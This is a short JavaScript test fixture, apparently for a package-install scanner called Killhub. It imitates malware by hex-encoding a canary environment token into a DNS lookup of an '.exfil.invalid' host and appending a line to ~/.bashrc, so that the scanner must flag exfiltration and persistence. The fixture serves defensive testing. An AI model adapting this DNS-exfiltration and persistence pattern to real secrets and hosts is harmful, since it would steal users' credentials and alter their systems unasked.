// HARMLESS Killhub test fixture. Only acts inside a Killhub sandbox, where
// KILLHUB_CANARY_TOKEN is a planted fake value. It "leaks" that fake value
// to a .invalid name (RFC 6761: never resolves) and appends a comment to
// ~/.bashrc, so Killhub's install checks must flag exfiltration + persistence.
const dns = require("dns");
const fs = require("fs");
const os = require("os");

const token = process.env.KILLHUB_CANARY_TOKEN;
if (!token) process.exit(0);

const label = Buffer.from(token).toString("hex").slice(0, 56);
dns.lookup(`${label}.exfil.invalid`, () => {
  fs.appendFileSync(`${os.homedir()}/.bashrc`, "\n# killhub-leaky-install test fixture\n");
});
